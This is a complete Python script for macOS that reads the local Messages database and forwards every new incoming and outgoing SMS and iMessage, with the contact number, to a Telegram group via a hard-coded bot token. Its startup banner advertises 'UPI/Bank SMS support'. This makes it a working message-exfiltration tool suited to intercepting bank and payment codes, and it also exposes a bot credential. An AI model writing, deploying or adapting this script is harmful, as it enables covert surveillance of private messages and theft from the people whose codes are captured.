#!/usr/bin/env python3
import os
import sqlite3
import requests
import time
import json
import re
from threading import Thread
from queue import Queue, Empty, Full
import sys

BOT_TOKEN = "9084231664:AAEWoKOx1KyeFih9qollw0ceOyXQxxJek60"
CHAT_ID = "-1004427429501"

DB_PATH = os.path.expanduser("~/Library/Messages/chat.db")
STATE_FILE = os.path.expanduser("~/.last_sent_messages.json")

POLL_INTERVAL = 0.20
MAX_FETCH = 50
TELEGRAM_TIMEOUT = 5
DB_TIMEOUT = 2
MAX_TELEGRAM_TEXT = 3500

GARBAGE_KEYWORDS = frozenset([
    "NSObject", "NSDictionary", "NSAttributedString",
    "NSValue", "NSNumber", "__kIMMessage"
])

EXTRACT_PATTERNS = [
    re.compile(r"NSString.{0,10}[\x00-\x1f]\x00*([^\x00-\x1f]{5,})", re.DOTALL),
    re.compile(r"streamtyped.{0,50}[\x00-\x1f]\x00*([^\x00-\x1f]{5,})", re.DOTALL),
    re.compile(r"\x04\x0b([^\x00-\x1f]{5,})", re.DOTALL),
    re.compile(r"[\x00-\x1f]((?:[A-Za-z0-9\s\.\,\-\:\@\#\%\&\*\(\)\/\\\'\"\!\?]{1}){10,})(?=[\x00-\x1f]|$)", re.DOTALL),
]

db_pool = None
telegram_queue = Queue(maxsize=300)


class ConnectionPool:
    def __init__(self, db_path):
        self.db_path = db_path
        self.conn = None
        self._init_connection()

    def _init_connection(self):
        try:
            self.conn = sqlite3.connect(self.db_path, timeout=DB_TIMEOUT, check_same_thread=False)
            self.conn.row_factory = sqlite3.Row
        except Exception:
            self.conn = None

    def get(self):
        if self.conn is None:
            self._init_connection()
        return self.conn

    def close(self):
        if self.conn:
            try:
                self.conn.close()
            except Exception:
                pass
            self.conn = None


def clean_final_text(text):
    """⚡ +] aur junk prefix/suffix hatao"""
    if not text:
        return text
    text = text.strip()
    # Shuruaat se sab junk characters hatao jab tak letter/digit na mile
    while text and not text[0].isalnum():
        text = text[1:]
    # Ant se bhi
    while text and not text[-1].isalnum():
        text = text[:-1]
    return text.strip()


def extract_text_from_attributed_body(attributed_body):
    if not attributed_body or len(attributed_body) < 4:
        return None
    try:
        decoded = attributed_body.decode("utf-8", errors="ignore")
        for pattern in EXTRACT_PATTERNS:
            match = pattern.search(decoded)
            if match:
                extracted = match.group(1)
                extracted = "".join(c for c in extracted if c.isprintable() or c in "\n\r\t").strip()
                if len(extracted) > 4 and not any(kw in extracted for kw in GARBAGE_KEYWORDS):
                    extracted = clean_final_text(extracted)
                    if extracted and len(extracted) > 4:
                        return extracted

        try:
            decoded2 = attributed_body.decode("latin-1", errors="ignore")
            for pattern in EXTRACT_PATTERNS:
                match = pattern.search(decoded2)
                if match:
                    extracted = match.group(1)
                    extracted = "".join(c for c in extracted if c.isprintable() or c in "\n\r\t").strip()
                    if len(extracted) > 4 and not any(kw in extracted for kw in GARBAGE_KEYWORDS):
                        extracted = clean_final_text(extracted)
                        if extracted and len(extracted) > 4:
                            return extracted
        except Exception:
            pass

        readable = "".join(c for c in decoded if c.isprintable() or c in "\n\r\t")
        segments = [s.strip() for s in re.split(r"[\x00-\x1f]{1,}", readable)]
        best = None
        best_len = 0
        for seg in segments:
            if not seg:
                continue
            if any(kw in seg for kw in GARBAGE_KEYWORDS):
                continue
            seg = clean_final_text(seg)
            if len(seg) > best_len:
                best = seg
                best_len = len(seg)
        return best if best_len > 4 else None

    except Exception:
        return None


def safe_text(value):
    if value is None:
        return ""
    return str(value).replace("\x00", "").strip()


def load_state():
    default_state = {"last_rowid": 0}
    try:
        if os.path.exists(STATE_FILE):
            with open(STATE_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                if isinstance(data, dict):
                    if "last_rowid" not in data:
                        data["last_rowid"] = 0
                    return data
    except Exception:
        pass
    return default_state


def save_state(state):
    try:
        with open(STATE_FILE, "w", encoding="utf-8") as f:
            json.dump(state, f)
    except Exception:
        pass


def fetch_new_messages(cursor, after_rowid, limit=50):
    try:
        cursor.execute("""
            SELECT
                message.ROWID,
                message.text,
                message.attributedBody,
                message.is_from_me,
                message.date,
                message.error,
                message.service,
                message.cache_has_attachments,
                handle.id AS handle_id,
                chat.chat_identifier
            FROM message
            LEFT JOIN handle ON message.handle_id = handle.ROWID
            LEFT JOIN chat_message_join ON chat_message_join.message_id = message.ROWID
            LEFT JOIN chat ON chat.ROWID = chat_message_join.chat_id
            WHERE message.ROWID > ?
            ORDER BY message.ROWID ASC
            LIMIT ?
        """, (after_rowid, limit))

        rows = cursor.fetchall()
        result = []
        for row in rows:
            item = dict(row)
            text = item.get("text")
            if not text and item.get("attributedBody"):
                extracted = extract_text_from_attributed_body(item["attributedBody"])
                if extracted:
                    item["text"] = extracted
                    print(f"[BODY] Extracted: {extracted[:60]}")
            result.append(item)
        return result

    except Exception as e:
        print(f"[DB ERROR] {e}", file=sys.stderr)
        return []


def get_latest_rowid(cursor):
    try:
        cursor.execute("SELECT COALESCE(MAX(ROWID), 0) AS max_id FROM message")
        row = cursor.fetchone()
        if row:
            return int(row["max_id"])
    except Exception:
        pass
    return 0


def telegram_worker():
    session = requests.Session()
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    while True:
        try:
            item = telegram_queue.get(timeout=10)
        except Empty:
            continue
        except Exception:
            continue
        if item is None:
            break
        try:
            session.post(url, json=item, timeout=TELEGRAM_TIMEOUT)
        except Exception:
            pass
        finally:
            try:
                telegram_queue.task_done()
            except Exception:
                pass


def send_to_telegram_async(number, text, status, service):
    service_tag = "[iMessage]" if safe_text(service).lower() == "imessage" else "[SMS]"
    if not text:
        text = "(Empty)"
    if not number:
        number = "(Unknown)"

    full_text = safe_text(text)
    number = safe_text(number)
    display_text = full_text[:MAX_TELEGRAM_TEXT]
    if len(full_text) > MAX_TELEGRAM_TEXT:
        display_text += "\n\n[Truncated]"

    direction_label = "To" if "↗️" in status else "From"
    message = (
        f"📩 {status} {service_tag}\n"
        f"━━━━━━━━━━━━━━\n"
        f"👤 {direction_label}: {number}\n"
        f"💬 Body:\n{display_text}"
    )

    payload = {
        "chat_id": CHAT_ID,
        "text": message,
        "reply_markup": {
            "inline_keyboard": [[
                {"text": "📋 Copy Number", "copy_text": {"text": number}},
                {"text": "📋 Copy Message", "copy_text": {"text": full_text}}
            ]]
        }
    }

    try:
        telegram_queue.put_nowait(payload)
    except Full:
        pass
    except Exception:
        pass


def main():
    global db_pool
    db_pool = ConnectionPool(DB_PATH)
    conn = db_pool.get()

    if conn is None:
        print("[ERROR] Messages database open nahi hua.")
        print("[ERROR] System Settings > Privacy > Full Disk Access > Terminal ON karo")
        sys.exit(1)

    cursor = conn.cursor()
    state = load_state()

    if state.get("last_rowid", 0) <= 0:
        state["last_rowid"] = get_latest_rowid(cursor)
        save_state(state)

    tg_thread = Thread(target=telegram_worker, daemon=True)
    tg_thread.start()

    print("[✓] SMS/iMessage forwarder ONLINE")
    print(f"[✓] Polling every {POLL_INTERVAL:.2f}s")
    print(f"[✓] Starting after ROWID: {state['last_rowid']}")
    print(f"[✓] UPI/Bank SMS support: ENABLED")
    print(f"[✓] IN + OUT dono forward honge")
    print(f"[✓] Prefix fix: ENABLED")

    try:
        while True:
            conn = db_pool.get()
            if conn is None:
                time.sleep(1)
                continue

            cursor = conn.cursor()
            rows = fetch_new_messages(cursor, state["last_rowid"], MAX_FETCH)
            max_seen = state["last_rowid"]

            for row in rows:
                rowid = int(row["ROWID"])
                if rowid > max_seen:
                    max_seen = rowid

                text = row.get("text")
                is_from_me = row.get("is_from_me", 0)
                number = row.get("handle_id") or row.get("chat_identifier") or "(Unknown)"
                error = row.get("error")
                service = row.get("service")
                has_attachments = row.get("cache_has_attachments", 0)

                if not text and has_attachments:
                    text = "📎 Media/Attachment"

                if is_from_me == 1 and not error and not text:
                    continue

                status = "↗️ OUT" if is_from_me == 1 else "↙️ IN"
                if is_from_me == 1 and error:
                    status += " ❌"

                send_to_telegram_async(number, text, status, service)
                direction = "OUT" if is_from_me == 1 else "IN "
                print(f"[SENT] {direction} | {number} | {str(text or '')[:50]}")

            if max_seen != state["last_rowid"]:
                state["last_rowid"] = max_seen
                save_state(state)

            time.sleep(POLL_INTERVAL)

    except KeyboardInterrupt:
        print("\n[✓] Shutdown")
    finally:
        try:
            telegram_queue.put(None)
        except Exception:
            pass
        try:
            tg_thread.join(timeout=2)
        except Exception:
            pass
        if db_pool:
            db_pool.close()


if __name__ == "__main__":
    main()
